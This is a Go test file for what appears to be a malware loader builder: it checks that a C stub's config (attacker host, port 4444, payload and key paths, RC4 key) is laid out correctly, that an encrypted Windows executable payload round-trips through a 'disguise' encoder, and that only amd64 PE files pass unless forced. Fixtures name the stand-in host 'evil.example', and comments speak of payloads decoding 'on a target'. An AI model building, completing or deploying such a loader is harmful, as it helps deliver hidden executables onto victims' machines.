package main

import (
	"bytes"
	"encoding/binary"
	"encoding/hex"
	"strings"
	"testing"
	"unsafe"

	"internal/sync-mesh/pkg/loaderpack"
)

// TestConfigLayoutMatchesC pins the Go field offsets against the same numbers
// stub.h pins with _Static_assert. If one side moves, one of the two tests fails
// instead of a payload decoding to garbage on a target.
func TestConfigLayoutMatchesC(t *testing.T) {
	var c Config
	got := map[string]uintptr{
		"marker":       unsafe.Offsetof(c.Marker),
		"marker_xor":   unsafe.Offsetof(c.MarkerXOR),
		"port":         unsafe.Offsetof(c.Port),
		"host":         unsafe.Offsetof(c.Host),
		"payload_path": unsafe.Offsetof(c.PayloadPath),
		"key_path":     unsafe.Offsetof(c.KeyPath),
		"rc4_key":      unsafe.Offsetof(c.RC4Key),
		"rc4_key_len":  unsafe.Offsetof(c.RC4KeyLen),
		"payload_len":  unsafe.Offsetof(c.PayloadLen),
	}
	for _, f := range configFieldOffsets {
		if got[f.name] != f.off {
			t.Errorf("field %s: Go offset %d, stub.h offset %d", f.name, got[f.name], f.off)
		}
	}
	if n := unsafe.Sizeof(c); n != cfgSize {
		t.Errorf("sizeof(Config) = %d, want %d (stub_config_t)", n, cfgSize)
	}
}

// TestEncodeConfigLayout checks the actual bytes land where C will read them.
func TestEncodeConfigLayout(t *testing.T) {
	var c Config
	c.Marker = marker
	c.MarkerXOR = ^marker
	c.Port = 4444
	c.RC4KeyLen = 5
	c.PayloadLen = 1234
	copy(c.Host[:], "evil.example")
	copy(c.PayloadPath[:], "/a/b.bin")
	copy(c.KeyPath[:], "/k")
	copy(c.RC4Key[:], "abcde")

	b := encodeConfig(c)
	if len(b) != cfgSize {
		t.Fatalf("encodeConfig len = %d, want %d", len(b), cfgSize)
	}
	le := binary.LittleEndian
	if v := le.Uint64(b[0:]); v != marker {
		t.Errorf("marker @0 = %#x, want %#x", v, marker)
	}
	if v := le.Uint64(b[8:]); v != ^marker {
		t.Errorf("marker_xor @8 = %#x, want %#x", v, ^marker)
	}
	if v := le.Uint16(b[16:]); v != 4444 {
		t.Errorf("port @16 = %d, want 4444", v)
	}
	if s := cstr(b[18 : 18+hostMax]); s != "evil.example" {
		t.Errorf("host @18 = %q", s)
	}
	if s := cstr(b[146 : 146+pathMax]); s != "/a/b.bin" {
		t.Errorf("payload_path @146 = %q", s)
	}
	if s := cstr(b[338 : 338+pathMax]); s != "/k" {
		t.Errorf("key_path @338 = %q", s)
	}
	if string(b[530:535]) != "abcde" {
		t.Errorf("rc4_key @530 = %q", b[530:535])
	}
	if b[594] != 5 {
		t.Errorf("rc4_key_len @594 = %d, want 5", b[594])
	}
	for i := 595; i < 600; i++ {
		if b[i] != 0 {
			t.Errorf("pad byte @%d = %#x, want 0", i, b[i])
		}
	}
	if v := le.Uint64(b[600:]); v != 1234 {
		t.Errorf("payload_len @600 = %d, want 1234", v)
	}
}

// TestPackRoundTrip builds a blob and reads it back the way the loader does:
// config at the marker, frame at cfg+608, decode with the config's own key.
func TestPackRoundTrip(t *testing.T) {
	stub := []byte("pretend flat .text blob\x00\x90\x90")
	payload := []byte("MZ-not-really-a-pe-but-pack-does-not-care")
	key := []byte("correct horse battery staple")

	blob, cfg, err := pack(packParams{
		stub:        stub,
		payload:     payload,
		key:         key,
		host:        "cdn.example",
		port:        443,
		payloadPath: "/o/p.dat",
		keyPath:     "/o/k.dat",
	})
	if err != nil {
		t.Fatalf("pack: %v", err)
	}

	if want := len(stub) + cfgSize + len(payload) + 4; len(blob) != want {
		t.Fatalf("blob len = %d, want %d (stub + config + frame)", len(blob), want)
	}
	if !bytes.Equal(blob[:len(stub)], stub) {
		t.Error("stub bytes not copied verbatim")
	}
	if !bytes.Equal(blob[len(stub):len(stub)+cfgSize], encodeConfig(cfg)) {
		t.Error("config bytes differ from encodeConfig(cfg)")
	}
	// The marker + complement pair find_config_in() scans for must be present.
	if v := binary.LittleEndian.Uint64(blob[len(stub):]); v != marker {
		t.Errorf("marker = %#x, want %#x", v, marker)
	}
	if v := binary.LittleEndian.Uint64(blob[len(stub)+8:]); v != ^marker {
		t.Errorf("marker_xor = %#x, want %#x", v, ^marker)
	}
	if want := uint64(len(payload) + 4); cfg.PayloadLen != want {
		t.Errorf("cfg.PayloadLen = %d, want %d (frame incl. header)", cfg.PayloadLen, want)
	}

	frame := blob[len(stub)+cfgSize:]
	if n := binary.BigEndian.Uint32(frame[:4]); int(n) != len(payload) {
		t.Errorf("frame header = %d, want %d", n, len(payload))
	}
	got, err := loaderpack.Decode(frame, key, loaderpack.DisguiseRaw)
	if err != nil {
		t.Fatalf("loaderpack.Decode: %v", err)
	}
	if !bytes.Equal(got, payload) {
		t.Errorf("decoded payload mismatch (%d vs %d bytes)", len(got), len(payload))
	}
}

// TestPackValidation covers the refusals that keep a mis-shaped config off a
// target: the fixed-size fields cannot silently truncate.
func TestPackValidation(t *testing.T) {
	ok := packParams{stub: []byte("s"), payload: []byte("p"), key: []byte("k")}

	cases := []struct {
		name  string
		mut   func(*packParams)
		subst string
	}{
		{"empty stub", func(p *packParams) { p.stub = nil }, "stub"},
		{"empty payload", func(p *packParams) { p.payload = nil }, "payload"},
		{"empty key", func(p *packParams) { p.key = nil }, "key"},
		{"long key", func(p *packParams) { p.key = bytes.Repeat([]byte("k"), keyMax+1) }, "key"},
		{"long host", func(p *packParams) { p.host = strings.Repeat("h", hostMax) }, "host"},
		{"long payload path", func(p *packParams) { p.payloadPath = strings.Repeat("p", pathMax) }, "payload path"},
		{"long key path", func(p *packParams) { p.keyPath = strings.Repeat("k", pathMax) }, "key path"},
	}
	for _, tc := range cases {
		p := ok
		tc.mut(&p)
		_, _, err := pack(p)
		if err == nil || !strings.Contains(err.Error(), tc.subst) {
			t.Errorf("%s: err = %v, want one mentioning %q", tc.name, err, tc.subst)
		}
	}
}

// TestRC4MatchesRFC6229 proves the Go side (loaderpack) and the C side (rc4_apply
// in hosttests/stubcheck.c) agree on the cipher by matching the SAME named vector.
// loaderpack encrypts an all-zero buffer, so the ciphertext IS the keystream.
func TestRC4MatchesRFC6229(t *testing.T) {
	key := []byte{0x01, 0x02, 0x03, 0x04, 0x05}
	want, _ := hex.DecodeString("b2396305f03dc027ccc3524a0a1118a8")
	frame, err := loaderpack.Encode(make([]byte, 16), key, loaderpack.DisguiseRaw)
	if err != nil {
		t.Fatalf("Encode: %v", err)
	}
	if !bytes.Equal(frame[4:20], want) {
		t.Errorf("keystream = %x, want %x (RFC 6229)", frame[4:20], want)
	}
}

// TestValidatePayload checks the PE32+ gate that mirrors exec_payload_impl's own
// refusal, with a hand-built header (no real Windows toolchain needed).
func TestValidatePayload(t *testing.T) {
	if _, err := validatePayload([]byte("not a pe at all"), false); err == nil {
		t.Error("non-PE accepted")
	}
	if _, err := validatePayload(fakePE(0x20b, 0xF0, machineAMD64), false); err != nil {
		t.Errorf("amd64 PE32+ rejected: %v", err)
	}
	if _, err := validatePayload(fakePE(0x10b, 0xE0, 0x014c), false); err == nil {
		t.Error("i386 PE32 accepted without -force")
	}
	if _, err := validatePayload(fakePE(0x20b, 0xF0, 0xaa64), false); err == nil {
		t.Error("arm64 PE32+ accepted without -force")
	}
	if _, err := validatePayload([]byte("not a pe at all"), true); err != nil {
		t.Errorf("-force rejected a non-PE: %v", err)
	}
}

// fakePE builds the smallest header debug/pe will parse: a DOS stub, a PE
// signature, a file header and an optional header of the given magic/size.
func fakePE(magic, optSize, machine uint16) []byte {
	b := make([]byte, 0x200)
	le := binary.LittleEndian
	b[0], b[1] = 'M', 'Z'
	le.PutUint32(b[0x3C:], 0x40)
	copy(b[0x40:], "PE\x00\x00")
	le.PutUint16(b[0x44:], machine)
	le.PutUint16(b[0x46:], 0) // NumberOfSections
	le.PutUint16(b[0x54:], optSize)
	oh := 0x58
	le.PutUint16(b[oh:], magic)
	le.PutUint32(b[oh+92:], 16)  // NumberOfRvaAndSizes (PE32 layout)
	le.PutUint32(b[oh+108:], 16) // NumberOfRvaAndSizes (PE32+ layout)
	return b
}

// cstr returns the NUL-terminated string at the start of b.
func cstr(b []byte) string {
	if i := bytes.IndexByte(b, 0); i >= 0 {
		return string(b[:i])
	}
	return string(b)
}
